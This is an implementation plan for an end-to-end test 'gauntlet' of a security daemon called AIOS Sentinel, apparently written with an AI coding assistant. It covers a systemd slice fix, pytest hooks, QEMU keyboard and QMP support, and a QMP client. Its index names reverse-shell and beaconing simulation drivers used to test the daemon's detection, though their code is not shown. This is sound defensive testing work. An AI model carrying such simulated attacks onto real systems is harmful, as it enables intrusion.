| Guest drivers (`gauntlet/drivers/`) | `alerts.py` (`cursor`, `after HASH TS [--rule R]`, `since-boot [--min SEV]`, `window FROM TO [--min SEV]`); `sysrq_probe.py`; `shutdown_probe.py`; `budget.py`; `beacon_report.py`; `dns_burst.py`; `devices.py` (`keyboard`, `spare-module`); `autoload.py`; `as_pid.sh`; `revshell_bash.sh`; `revshell_py.sh` |
| `rows.py` | `ASSETS`, `BIN`, `DRIVERS`, `HOST_IP`, `UNIT`, `SLICE`, `QUARANTINE_SLICE`, `RUN_QUARANTINE`, `EPERM`, `EROFS`; `token`, `helper`, `driver`, `sh`, `user_cmd`, `system_unit_cmd`, `unit_prop_cmd`, `props_cmd`, `parse_props`, `stop_unit_cmd`; `HelperResult`, `parse_helper`, `assert_refused`, `assert_ran`, `map_refusals`; `wait_until`; `dns_setup`, `dns_teardown`; `Cursor`, `CURSOR_CMD`, `parse_cursor`, `parse_alerts`, `alert_seconds`, `summarize`; `Row`, `Expect`, `missing`, `found`, `unexpected`, `AlertWatch` (`.wait`, `.absent`); `Frozen`; `Invariants`, `INVARIANT_PROPS`, `FORBIDDEN_RULES`, `invariant_problems`; `StormBrake`; `BUDGET_CPU_PERCENT`, `BUDGET_RSS_KIB`, `cpu_percent`, `budget_problems`; `sysrq_problems`; `shutdown_problems`; `gap_in`, `since_beat_in`; `beacon_problems`; `Refusal`, `REFUSALS`, `fill`; `dump_commands`, `render_dump`, `resync` |
| `test_sentinel.py` | `Gauntlet`, `Beacon`; fixtures `net`, `g`, `row_guard`; `LIVE_CONFIG_EDIT`, `NOW_LINE`, `LATER_LINE`; the 24 tests of `GAUNTLET_ROWS` (`test_100_…` to `test_700_…`) |
| Guest paths | `/run/gauntlet` (the CD), `/run/gauntlet-probe/`, `/run/gauntlet-shutdown/`, `/run/gauntlet-config/`, `/run/systemd/system/aios-sentinel.service.d/90-gauntlet-restart.conf`, `/run/systemd/system/gauntletprobe.slice`; units `gauntlet-sysrq-probe.service`, `gauntlet-shutdown-probe.service` |
| Make | `e2e` (base, then gauntlet), `e2e-gauntlet`; `e2e-unit` runs both unit files with `-p pytester` |
| Host files | `build/e2e/gauntlet/{disk.qcow2, OVMF_VARS.4m.fd, tpm/, serial.log, serial-attempt<N>.log, qmp.sock, assets/assets.iso, dumps/<test>.txt, budget.json}` |

---

## File Structure

| File | Task | Responsibility |
|---|---|---|
| `packaging/aios-sentinel/aios_sentinel.slice` (modify), `tests/bats/sentinel-pkgbuild.bats` (modify) | 1 | 4.0: the slice refuses a manual stop |
| `tests/e2e/conftest.py` (modify), `tests/e2e/test_gauntlet_unit.py` (create), `Makefile` (modify) | 2 | every pass counted, every phase report kept, any failure flagged; `e2e-unit` runs both unit files |
| `tests/e2e/vm.py` (modify), `tests/e2e/test_harness_unit.py` (modify) | 3, 4 | the gauntlet's VM (keyboard, QMP, assets CD); the QMP client |
| `tests/e2e/test_e2e.py` (modify), `tests/e2e/test_harness_unit.py` (modify) | 5 | `install_from_iso`, retried on network steps only |
| `tests/e2e/hostnet.py` (create) | 6 | accept-counting listeners, the NXDOMAIN stub |
| `tests/e2e/gauntlet/src/*.c`, `gauntlet.h` (create), `tests/e2e/assets.py` (create) | 7, 8, 12 | static helpers; compile, check, stage, pack |
| `tests/e2e/gauntlet/drivers/*.py`, `*.sh` (create) | 9, 10, 11 | guest drivers |
| `tests/e2e/rows.py` (create) | 13, 14, 15 | row mechanics |
| `Makefile` (modify) | 11, 16 | the driver scripts shellchecked; `e2e`, `e2e-gauntlet` |
| `tests/e2e/test_sentinel.py` (create) | 17–23, 25 | the gauntlet |
| `manifest/manifest.toml`, `aios-cli/crates/aios-manifest/tests/default_manifest.rs` (modify) | 24 | the exitrd generator masked (open question 12a) |
| `docs/superpowers/specs/2026-12-02-sentinel-s5-design.md`, `docs/superpowers/specs/2026-11-12-sentinel-core-design.md` (modify) | 26 | §4.5, §14, §15, §17.11 |

Unit-test counts (`make e2e-unit`): `test_harness_unit.py` 37 → 41 (Task 3) → 43 (4) → 45 (5); `test_gauntlet_unit.py` 3 (Task 2) → 10 (6) → 20 (7) → 28 (8) → 35 (9) → 41 (10) → 49 (11) → 52 (12) → 62 (13) → 74 (14) → 84 (15) → 85 (16) → 86 (17) → 87 (18) → 88 (20). The gauntlet's rows: 1 (Task 17) → 7 (18) → 14 (19) → 20 (20) → 21 (21) → 22 (22) → 23 (23) → 24 (25).

---
## Task 1: `aios_sentinel.slice` refuses a manual stop (4.0)

**Files:**
- Modify: `packaging/aios-sentinel/aios_sentinel.slice`
- Modify: `tests/bats/sentinel-pkgbuild.bats` (one test after `the daemon's slice is not stopped at shutdown`)

s4-v2 4.0: `systemctl stop aios_sentinel.slice` carries a stop to the unit (the slice has no `RefuseManualStop`): the manager's SIGTERM and SIGKILL are refused by §1's guard, the unit ends `failed`, the daemon runs on unsupervised, and a later `start` loops on the instance lock. The slice gets `RefuseManualStop=yes`; the unit keeps its own. The gauntlet row is the refusal sweep's case `systemctl stop the slice` (Task 21). What `RefuseManualStop` does not cover — a stop pulled in by another unit's transaction — is open question 12b and a §4.5 limit (Task 26).

- [ ] **Step 1: Write the failing test**

In `tests/bats/sentinel-pkgbuild.bats`, insert after the test `the daemon's slice is not stopped at shutdown`:

```bash
@test "the daemon's slice refuses a manual stop, as its unit does" {
    # S5 §4.0: a stop of the slice reached the unit as a dependency; the
    # manager's signals are refused, so the unit ended failed with the
    # daemon running on unsupervised.
    grep -Eqx 'RefuseManualStop=yes' "$SLICE"
    grep -Eqx 'RefuseManualStop=yes' "$UNIT"
}
```

- [ ] **Step 2: Run it and see it fail**

Run: `bats tests/bats/sentinel-pkgbuild.bats` (on a host without bats: `build/tools/bats-core/bin/bats tests/bats/sentinel-pkgbuild.bats`)
Expected: `15 tests, 1 failure` — `not ok … the daemon's slice refuses a manual stop, as its unit does` (the slice's `grep` exits 1).

- [ ] **Step 3: Refuse the manual stop**

Replace the whole of `packaging/aios-sentinel/aios_sentinel.slice` with:

```ini
# AIOS Sentinel's own slice (S5 §1.2). The daemon refuses every signal but
# those of PID 1 running systemd-shutdown, so the manager must never try to
# stop it: system.slice is stopped at shutdown (its default Conflicts= and
# Before= on shutdown.target), which would stop every unit in it and wait out
# the stop timeout on a daemon that does not die. This slice has none of
# that; systemd-shutdown's final SIGTERM ends the daemon (it exits 0 on it).
#
# No dash in its name (S5 §1.5): systemd reads every dash of a slice name as
# a level of the tree, so "aios-sentinel-daemon.slice" sat in implicit
# aios.slice and aios-sentinel.slice, with default dependencies (stopped at
# shutdown) and limits of their own. This one sits directly under -.slice,
# which is never stopped, and holds only the daemon: the cgroup guard refuses
# every write in it but PID 1's (sentinel_common::wire::DAEMON_SLICE).
#
# RefuseManualStop (S5 §4.0): `systemctl stop aios_sentinel.slice` carried a
# stop to the unit, which refuses only a stop asked for it by name; the
# manager's SIGTERM and SIGKILL were refused, so the unit ended failed with
# the daemon running on unsupervised. systemd still runs a stop that another
# unit's start pulls in (Conflicts=): see S5 §4.5.

[Unit]
Description=AIOS: Sentinel's slice, kept until the final shutdown
DefaultDependencies=no
IgnoreOnIsolate=yes
RefuseManualStop=yes
```

- [ ] **Step 4: Run the tests and the unit check**

Run: `bats tests/bats/sentinel-pkgbuild.bats`
Expected: `15 tests, 0 failures`.

Run: `make unit-check`
Expected: no output from `systemd-analyze verify` about `build/unit-check/aios_sentinel.slice` (the target exits 0).

- [ ] **Step 5: Commit**

```bash
make check
git add packaging/aios-sentinel/aios_sentinel.slice tests/bats/sentinel-pkgbuild.bats
git commit -F - <<'MSG'
fix(sentinel): aios_sentinel.slice refuses a manual stop (S5 §4.0)

systemctl stop of the slice carried a stop to the unit: the manager's SIGTERM
and SIGKILL are refused by the self-guard, so the unit ended failed with the
daemon running on unsupervised. The unit already refused a stop by name. The
gauntlet's refusal sweep asserts both.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 2: Every pass counted, every phase report kept — the gauntlet's unit-test file

**Files:**
- Create: `tests/e2e/test_gauntlet_unit.py`
- Modify: `tests/e2e/conftest.py` (`pytest_runtest_makereport`)
- Modify: `Makefile` (`e2e-unit`)

s4-v2 4.1–4.2: the gauntlet is a module of its own and **not** incremental (a failed row must not xfail the rest), yet its fixture keeps the VM after any failure, its failure dump must know that the row just failed, and a broken global invariant fails a row's *teardown*. Today passes are counted only for incremental items (`conftest.py:26-28` returns early), no fixture sees a test's outcome, and nothing records a failed setup or teardown.

- [ ] **Step 1: Write the failing tests**

Create `tests/e2e/test_gauntlet_unit.py`:

```python
"""Unit tests of the Sentinel gauntlet's harness (S5 §4): no VM, no root. The C helpers are
compiled with the host's `cc -static` and run here; the guest drivers run under this Python
against fake CLIs, fake systemctl scripts and fake /proc and /sys trees. Part of `make check`
(make e2e-unit, which loads the pytester plugin for the conftest tests)."""

from __future__ import annotations

import json
import textwrap
from pathlib import Path

import pytest

HERE = Path(__file__).resolve().parent


# --- conftest.py -------------------------------------------------------------------------


def test_every_pass_is_counted_and_each_phase_report_is_kept(pytester: pytest.Pytester, tmp_path: Path) -> None:
    # The gauntlet's fixture keeps its VM unless every test passed, and its failure dump needs
    # to know that the row just failed; the module is not incremental.
    pytester.makeconftest((HERE / "conftest.py").read_text())
    counts, reports = tmp_path / "counts.json", tmp_path / "reports.txt"
    pytester.makepyfile(
        test_counted=textwrap.dedent(
            f"""
            import json
            import pytest

            @pytest.fixture(scope="module")
            def vm(request):
                yield
                with open({str(counts)!r}, "w") as f:
                    json.dump({{"passed": getattr(request.node, "_aios_passed", 0),
                               "any_failed": getattr(request.node, "_aios_any_failed", False)}}, f)

            @pytest.fixture
            def watch(request):
                yield
                with open({str(reports)!r}, "a") as f:
                    f.write(f"{{request.node.name}} {{request.node.rep_call.failed}}\\n")

            def test_a(vm, watch):
                pass

            def test_b(vm, watch):
                assert False

            def test_c(vm, watch):
                pass
            """
        )
    )

    result = pytester.runpytest("-p", "no:cacheprovider")

    result.assert_outcomes(passed=2, failed=1)
    assert json.loads(counts.read_text()) == {"passed": 2, "any_failed": True}
    assert reports.read_text().splitlines() == ["test_a False", "test_b True", "test_c False"]


def test_a_teardown_error_counts_against_the_module(pytester: pytest.Pytester, tmp_path: Path) -> None:
    # The gauntlet's global invariants are checked in each row's teardown: a breach must keep
    # the VM although every row's own call passed.
    pytester.makeconftest((HERE / "conftest.py").read_text())
    counts = tmp_path / "counts.json"
    pytester.makepyfile(
        test_torn=textwrap.dedent(
            f"""
            import json
            import pytest

            @pytest.fixture(scope="module")
            def vm(request):
                yield
                with open({str(counts)!r}, "w") as f:
                    json.dump({{"passed": getattr(request.node, "_aios_passed", 0),
                               "any_failed": getattr(request.node, "_aios_any_failed", False)}}, f)

            @pytest.fixture
            def invariants(request):
                yield
                if request.node.name == "test_x":
                    pytest.fail("NRestarts=1")

            def test_x(vm, invariants):
                pass

            def test_y(vm, invariants):
                pass
            """
        )
    )

    result = pytester.runpytest("-p", "no:cacheprovider")

    result.assert_outcomes(passed=2, errors=1)
    assert json.loads(counts.read_text()) == {"passed": 2, "any_failed": True}


def test_an_incremental_module_still_xfails_after_a_failure(pytester: pytest.Pytester) -> None:
    pytester.makeconftest((HERE / "conftest.py").read_text())
    pytester.makepyfile(
        test_steps=textwrap.dedent(
            """
            import pytest

            pytestmark = pytest.mark.incremental

            def test_1():
                pass

            def test_2():
                assert False

            def test_3():
                pass
            """
        )
    )

    result = pytester.runpytest("-p", "no:cacheprovider")

    result.assert_outcomes(passed=1, failed=1, xfailed=1)
```

- [ ] **Step 2: Run them and see the first two fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `2 failed, 1 passed` — the counting test's inner run errors (`AttributeError: … has no attribute 'rep_call'`) and its `counts.json` reads `{"passed": 0, "any_failed": false}`; the teardown test reads `{"passed": 0, "any_failed": false}`. The incremental test passes (it guards the base suite's behaviour).

- [ ] **Step 3: Count every pass, keep every report, flag every failure**

In `tests/e2e/conftest.py`, change the module docstring to

```python
"""pytest setup for tests/e2e: ordered e2e steps, pass and failure counting, the --keep-vm
option."""
```

and replace the whole `pytest_runtest_makereport` function with:

```python
@pytest.hookimpl(hookwrapper=True)
def pytest_runtest_makereport(item: pytest.Item, call: pytest.CallInfo):
    outcome = yield
    report = outcome.get_result()
    # Each phase's report, for fixtures that act on a failed test (the gauntlet's dump).
    setattr(item, f"rep_{report.when}", report)
    if report.failed:
        # A failed setup or teardown (the gauntlet's invariant check) keeps the VM too.
        item.parent._aios_any_failed = True  # type: ignore[attr-defined]
    if call.when == "call" and report.passed:
        # A module's VM fixture deletes its disk only if all of the module's tests passed.
        item.parent._aios_passed = getattr(item.parent, "_aios_passed", 0) + 1  # type: ignore[attr-defined]
    if "incremental" in item.keywords and call.when == "call" and call.excinfo is not None:
        item.parent._aios_failed = item.name  # type: ignore[attr-defined]
```

- [ ] **Step 4: Load pytester and run both unit files in `make e2e-unit`**

In `Makefile`, replace

```make
# The e2e harness's own tests: no VM, no root (spec §9).
e2e-unit: tools
	$(PYTEST) -p no:cacheprovider -q tests/e2e/test_harness_unit.py
```

with

```make
# The e2e harness's own tests: no VM, no root (spec §9, S5 §4). pytester runs the conftest
# tests in test_gauntlet_unit.py.
e2e-unit: tools
	$(PYTEST) -p no:cacheprovider -p pytester -q tests/e2e/test_harness_unit.py tests/e2e/test_gauntlet_unit.py
```

- [ ] **Step 5: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `3 passed`.

Run: `make e2e-unit`
Expected: `40 passed` (the 37 harness tests and the 3 new ones).

- [ ] **Step 6: Commit**

```bash
make check
git add tests/e2e/conftest.py tests/e2e/test_gauntlet_unit.py Makefile
git commit -F - <<'MSG'
test(e2e): count every pass, keep each phase's report, flag any failure (S5 §4.1)

The gauntlet is a module of its own and not incremental: its fixture keeps the
VM after any failed phase (a broken global invariant fails a row's teardown),
and its failure dump needs to see that a row just failed. make e2e-unit gains
test_gauntlet_unit.py and -p pytester.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 3: The gauntlet's VM — a virtio keyboard, a QMP socket and the assets CD

**Files:**
- Modify: `tests/e2e/vm.py` (`VmConfig`, `qemu_argv`, `gauntlet_config`, `Vm.__init__`, `Vm.start`, `missing_requirements`)
- Modify: `tests/e2e/test_harness_unit.py` (imports; four tests after `test_the_boots_after_the_install_have_no_iso_or_install_config_and_the_same_state`)

s4-v2 4.1: "QEMU gains `-device virtio-keyboard-pci` (input-device rows) and a QMP socket (`sysrq-i`)"; the assets are a read-only CD-ROM. All three belong to the gauntlet's VM only (open question 12c): `VmConfig.gauntlet` adds the keyboard and QMP to **every** boot of that VM, which keeps the install/later difference at `1 + 4 + 2`; `Vm(cfg, assets=…)` attaches the image to boots from the disk only, without a `bootindex`, so the firmware keeps booting the disk. The gauntlet's VM lives in `build/e2e/gauntlet/`, so `make e2e`'s second suite never touches the base suite's disk.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_harness_unit.py`, add `gauntlet_config` to the `from .vm import (…)` list (alphabetical: after `find_iso`), and insert after `test_the_boots_after_the_install_have_no_iso_or_install_config_and_the_same_state`:

```python
def test_the_gauntlets_vm_has_a_keyboard_and_a_qmp_socket_on_every_boot(tmp_path: Path) -> None:
    # S5 §4.1: the input rows open the keyboard's /dev/input/event*; the SysRq row sends its
    # keys through QMP. The base suite's VM has neither.
    cfg = gauntlet_config(VmConfig(workdir=tmp_path, iso=Path("/out/aios.iso")))

    assert (cfg.workdir, cfg.iso, cfg.gauntlet) == (tmp_path / "gauntlet", Path("/out/aios.iso"), True)
    install, later = qemu_argv(cfg, install=True), qemu_argv(cfg, install=False)
    for argv in (install, later):
        assert option(argv, "-device").count("virtio-keyboard-pci") == 1
        assert option(argv, "-qmp") == [f"unix:{tmp_path}/gauntlet/qmp.sock,server=on,wait=off"]
        assert option(argv, "-monitor") == ["none"]
    assert len(install) - len(later) == 1 + 4 + 2
    base = qemu_argv(VmConfig(workdir=tmp_path, iso=None), install=False)
    assert "virtio-keyboard-pci" not in option(base, "-device") and "-qmp" not in base


def test_the_gauntlet_assets_are_a_read_only_cdrom_on_a_boot_from_the_disk(tmp_path: Path) -> None:
    cfg = VmConfig(workdir=tmp_path, iso=None)
    assets = tmp_path / "assets.iso"

    plain, with_assets = qemu_argv(cfg, install=False), qemu_argv(cfg, install=False, assets=assets)

    assert f"if=none,id=assets,media=cdrom,readonly=on,format=raw,file={assets}" in option(with_assets, "-drive")
    # No bootindex: the firmware keeps booting the disk.
    assert "ide-cd,drive=assets" in option(with_assets, "-device")
    assert len(with_assets) - len(plain) == 4
    assert not any("id=assets" in a or "drive=assets" in a for a in plain)


def test_the_install_boot_takes_no_assets_and_an_asset_path_no_comma(tmp_path: Path) -> None:
    cfg = VmConfig(workdir=tmp_path, iso=Path("/out/aios.iso"))

    with pytest.raises(ValueError, match="no gauntlet assets"):
        qemu_argv(cfg, install=True, assets=tmp_path / "assets.iso")
    with pytest.raises(ValueError, match="may not contain ','"):
        qemu_argv(cfg, install=False, assets=tmp_path / "a,b.iso")


def test_a_vms_assets_go_to_its_boots_from_the_disk_only(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for name, text in (("qemu", f"#!{sys.executable}\n{FAKE_QEMU}"), ("swtpm", f"#!{sys.executable}\n{FAKE_SWTPM}")):
        (bin_dir / name).write_text(text)
        (bin_dir / name).chmod(0o755)
    (bin_dir / "qemu-img").write_text('#!/bin/sh\n: > "$5"\n')
    (bin_dir / "qemu-img").chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}:{os.environ['PATH']}")
    (tmp_path / "VARS.fd").write_bytes(b"vars")
    cfg = gauntlet_config(
        VmConfig(
            workdir=tmp_path / "vm",
            iso=tmp_path / "aios.iso",
            ovmf_code=tmp_path / "CODE.fd",
            ovmf_vars=tmp_path / "VARS.fd",
            qemu=str(bin_dir / "qemu"),
            swtpm=str(bin_dir / "swtpm"),
        )
    )
    assets = tmp_path / "assets.iso"
    vm = Vm(cfg, assets=assets)
    vm.prepare(E2E_INSTALL)

    with vm:
        vm.start(install=True)
        vm.serial.expect(r"rebooting into AIOS", 5)
        vm.wait_until_off(10)
        vm.start(install=False)
        vm.serial.expect(r"Please enter passphrase", 5)

    started = [json.loads(line) for line in (cfg.workdir / "qemu-starts.jsonl").read_text().splitlines()]
    assert started == [qemu_argv(cfg, install=True), qemu_argv(cfg, install=False, assets=assets)]
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -q tests/e2e/test_harness_unit.py`
Expected: collection fails with `ImportError: cannot import name 'gauntlet_config' from 'e2e.vm'`.

- [ ] **Step 3: The configuration, the command line and the VM**

In `tests/e2e/vm.py`, add `import dataclasses` to the imports (after `from __future__ import annotations`, alphabetically before `import os`).

In `class VmConfig`, after the line `kvm: Path = Path("/dev/kvm")`, add:

```python
    # The Sentinel gauntlet's VM (S5 §4.1): a virtio keyboard and a QMP socket on every boot.
    gauntlet: bool = False
```

and after the `tpm_socket` property add:

```python
    @property
    def qmp_socket(self) -> Path:
        return self.workdir / "qmp.sock"
```

Replace the signature, docstring and first check of `qemu_argv`:

```python
def qemu_argv(cfg: VmConfig, *, install: bool) -> list[str]:
    """The QEMU command line (spec §9): for the install boot from the ISO, or for a boot of
    the installed disk."""
    if install and cfg.iso is None:
        raise ValueError("the install boot needs the ISO")
```

with

```python
def qemu_argv(cfg: VmConfig, *, install: bool, assets: Path | None = None) -> list[str]:
    """The QEMU command line (spec §9): for the install boot from the ISO, or for a boot of
    the installed disk, optionally with the gauntlet's assets image as a read-only CD-ROM
    (S5 §4.1). The gauntlet's VM also has a virtio keyboard and a QMP socket."""
    if install and cfg.iso is None:
        raise ValueError("the install boot needs the ISO")
    if install and assets is not None:
        raise ValueError("the install boot takes no gauntlet assets")
```

In the same function, replace

```python
            # The installer's reboot ends QEMU, so the next power-on is without the ISO.
            "-no-reboot",
        ]
    argv += [
```

with

```python
            # The installer's reboot ends QEMU, so the next power-on is without the ISO.
            "-no-reboot",
        ]
    if assets is not None:
        argv += [
            "-drive", f"if=none,id=assets,media=cdrom,readonly=on,format=raw,file={_opt(assets)}",
            # No bootindex: the firmware keeps booting the disk.
            "-device", "ide-cd,drive=assets",
        ]
    argv += [
```

and replace the function's last lines

```python
        "-monitor", "none",
        "-parallel", "none",
    ]
    return argv
```

with

```python
        "-monitor", "none",
        "-parallel", "none",
    ]
    if cfg.gauntlet:
        argv += [
            # The input rows open its /dev/input/event* (core spec §14 assumed one); the SysRq
            # row presses alt+SysRq+i on it through QMP.
            "-device", "virtio-keyboard-pci",
            "-qmp", f"unix:{_opt(cfg.qmp_socket)},server=on,wait=off",
        ]
    return argv
```

In `missing_requirements`, replace

```python
    if max(len(os.fsencode(p)) for p in (cfg.serial_socket, cfg.tpm_socket)) > UNIX_PATH_MAX:
```

with

```python
    if max(len(os.fsencode(p)) for p in (cfg.serial_socket, cfg.tpm_socket, cfg.qmp_socket)) > UNIX_PATH_MAX:
```

After `default_config`, add:

```python
def gauntlet_config(base: VmConfig) -> VmConfig:
    """The Sentinel gauntlet's VM (S5 §4.1): the base suite's ISO and firmware, its own
    directory (build/e2e/gauntlet/), a virtio keyboard and a QMP socket."""
    return dataclasses.replace(base, workdir=base.workdir / "gauntlet", gauntlet=True)
```

In `class Vm`, replace

```python
    def __init__(self, cfg: VmConfig):
        self.cfg = cfg
```

with

```python
    def __init__(self, cfg: VmConfig, assets: Path | None = None):
        self.cfg = cfg
        # The gauntlet's assets image, attached to every boot from the disk (S5 §4.1).
        self.assets = assets
```

and in `start`, replace

```python
        for sock in (cfg.tpm_socket, cfg.serial_socket):
            sock.unlink(missing_ok=True)
```

with

```python
        for sock in (cfg.tpm_socket, cfg.serial_socket, cfg.qmp_socket):
            sock.unlink(missing_ok=True)
```

and `qemu_argv(cfg, install=install)` with `qemu_argv(cfg, install=install, assets=None if install else self.assets)`.

- [ ] **Step 4: Run the harness tests**

Run: `$PYTEST -p no:cacheprovider -q tests/e2e/test_harness_unit.py`
Expected: `41 passed` — the 4 new tests, and the 37 old ones unchanged (the base VM's command line is what it was).

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/vm.py tests/e2e/test_harness_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's VM gets a virtio keyboard, a QMP socket and the assets CD (S5 §4.1)

Only the gauntlet's VM (build/e2e/gauntlet/): the base suite's command line is
unchanged. The assets image is attached to boots from the disk, without a
bootindex.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Task 4: A QMP client for the SysRq row

**Files:**
- Modify: `tests/e2e/vm.py` (imports; `QmpError`, `Qmp`, `Vm.qmp`)
- Modify: `tests/e2e/test_harness_unit.py` (imports; a fake QMP server and two tests at the end of the `vm.py` section)

s4-v2 4.3 step 6: "QMP `send-key alt-sysrq-i` (the kernel SIGKILLs every process but PID 1)". QMP is one JSON object per line each way: QEMU greets, the client negotiates `qmp_capabilities`, then each command gets a `return` or an `error`, with asynchronous `event`s interleaved. The client is ~50 lines of the standard library; it is unit-tested against a fake server that interleaves an event.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_harness_unit.py`, add `Qmp` and `QmpError` to the `from .vm import (…)` list (alphabetical: after `E2E_INSTALL`, `FW_CFG_NAME`, `REPO`), and append to the `vm.py` section (after `test_a_workdir_too_long_for_unix_sockets_is_reported`):

```python
class FakeQmp:
    """QEMU's side of a QMP socket: the greeting, then answer(request) -> the lines to send,
    for each request line. Records every request."""

    def __init__(self, path: Path, answer: Callable[[dict], list[dict]]):
        self.requests: list[dict] = []
        self._answer = answer
        self._server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self._server.bind(str(path))
        self._server.listen(1)
        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()

    def _serve(self) -> None:
        conn, _ = self._server.accept()
        with conn:
            conn.sendall(b'{"QMP": {"version": {"qemu": {"major": 10}}, "capabilities": []}}\r\n')
            buffer = b""
            while True:
                data = conn.recv(4096)
                if not data:
                    return
                buffer += data
                while b"\n" in buffer:
                    line, buffer = buffer.split(b"\n", 1)
                    request = json.loads(line)
                    self.requests.append(request)
                    conn.sendall(b"".join(json.dumps(r).encode() + b"\r\n" for r in self._answer(request)))

    def join(self) -> None:
        self._thread.join(timeout=10)
        self._server.close()


def test_qmp_negotiates_and_presses_keys_through_interleaved_events(tmp_path: Path) -> None:
    def answer(request: dict) -> list[dict]:
        if request["execute"] == "send-key":
            return [{"event": "RTC_CHANGE", "data": {"offset": 0}}, {"return": {}}]
        return [{"return": {}}]

    fake = FakeQmp(tmp_path / "qmp.sock", answer)
    qmp = Qmp.connect(tmp_path / "qmp.sock", timeout=5)
    qmp.send_key("alt", "sysrq", "i")
    qmp.close()
    fake.join()

    assert fake.requests == [
        {"execute": "qmp_capabilities"},
        {
            "execute": "send-key",
            "arguments": {
                "keys": [{"type": "qcode", "data": k} for k in ("alt", "sysrq", "i")],
                "hold-time": 200,
            },
        },
    ]


def test_a_qmp_error_names_the_command_and_qemus_description(tmp_path: Path) -> None:
    def answer(request: dict) -> list[dict]:
        if request["execute"] == "send-key":
            return [{"error": {"class": "GenericError", "desc": "Parameter 'keys.0' does not accept value 'sysrqq'"}}]
        return [{"return": {}}]

    fake = FakeQmp(tmp_path / "qmp.sock", answer)
    qmp = Qmp.connect(tmp_path / "qmp.sock", timeout=5)
    with pytest.raises(QmpError, match=r"^send-key: Parameter 'keys.0' does not accept value 'sysrqq'$"):
        qmp.send_key("sysrqq")
    qmp.close()
    fake.join()
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -q tests/e2e/test_harness_unit.py`
Expected: collection fails with `ImportError: cannot import name 'Qmp' from 'e2e.vm'`.

- [ ] **Step 3: Write the client**

In `tests/e2e/vm.py`, add `import json` and `import socket` to the imports (alphabetical: `import dataclasses`, `import json`, `import os`, `import shutil`, `import socket`, `import subprocess`, …). Before `class Vm`, add:

```python
class QmpError(RuntimeError):
    """QEMU answered a QMP command with an error, or the socket went away."""


class Qmp:
    """QEMU's machine protocol on the gauntlet VM's unix socket (S5 §4.1): one JSON object
    per line each way. The SysRq row presses alt+SysRq+i through it; send-key reaches the
    guest's active keyboard, the virtio one once its driver is up."""

    def __init__(self, sock: socket.socket, timeout: float):
        self._sock = sock
        self._sock.settimeout(timeout)
        self._buffer = b""
        greeting = self._read()
        if "QMP" not in greeting:
            raise QmpError(f"no QMP greeting: {greeting}")
        self.execute("qmp_capabilities")

    @classmethod
    def connect(cls, path: Path, timeout: float = 10.0) -> Qmp:
        sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        try:
            sock.settimeout(timeout)
            sock.connect(str(path))
            return cls(sock, timeout)
        except BaseException:
            sock.close()
            raise

    def _read(self) -> dict:
        while b"\n" not in self._buffer:
            chunk = self._sock.recv(65536)
            if not chunk:
                raise QmpError("QEMU closed the QMP socket")
            self._buffer += chunk
        line, self._buffer = self._buffer.split(b"\n", 1)
        return json.loads(line)

    def execute(self, command: str, arguments: dict | None = None) -> object:
        """Run one command; its `return`, or QmpError with QEMU's description."""
        message: dict = {"execute": command}
        if arguments is not None:
            message["arguments"] = arguments
        self._sock.sendall(json.dumps(message).encode() + b"\n")
        while True:
            reply = self._read()
            if "event" in reply:
                continue  # asynchronous events interleave with replies
            if "error" in reply:
                raise QmpError(f"{command}: {reply['error'].get('desc', reply['error'])}")
            if "return" in reply:
                return reply["return"]

    def send_key(self, *keys: str, hold_ms: int = 200) -> None:
        """Press `keys` (QEMU qcodes: alt, sysrq, i) together and release them after
        hold_ms."""
        self.execute(
            "send-key",
            {"keys": [{"type": "qcode", "data": k} for k in keys], "hold-time": hold_ms},
        )

    def close(self) -> None:
        self._sock.close()
```

In `class Vm`, after `wait_until_off`, add:

```python
    def qmp(self) -> Qmp:
        """A QMP connection to the running gauntlet VM (VmConfig.gauntlet)."""
        if not self.cfg.gauntlet:
            raise ValueError("only the gauntlet's VM has a QMP socket")
        return Qmp.connect(self.cfg.qmp_socket)
```

- [ ] **Step 4: Run the harness tests**

Run: `$PYTEST -p no:cacheprovider -q tests/e2e/test_harness_unit.py`
Expected: `43 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/vm.py tests/e2e/test_harness_unit.py
git commit -F - <<'MSG'
test(e2e): a QMP client for the gauntlet's VM (S5 §4.3 step 6)

Capabilities negotiation, commands with their return or QEMU's error, events
skipped, and send-key for the SysRq row's alt+SysRq+i.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 5: One install for both suites, retried only on a network step

**Files:**
- Modify: `tests/e2e/test_e2e.py` (constants after `INSTALL_FAILURE`; `is_network_failure`, `run_install`, `install_from_iso` after `expect_install`; `test_01`)
- Modify: `tests/e2e/test_harness_unit.py` (the `test_e2e` import; two tests at the end of the install-wait tests)

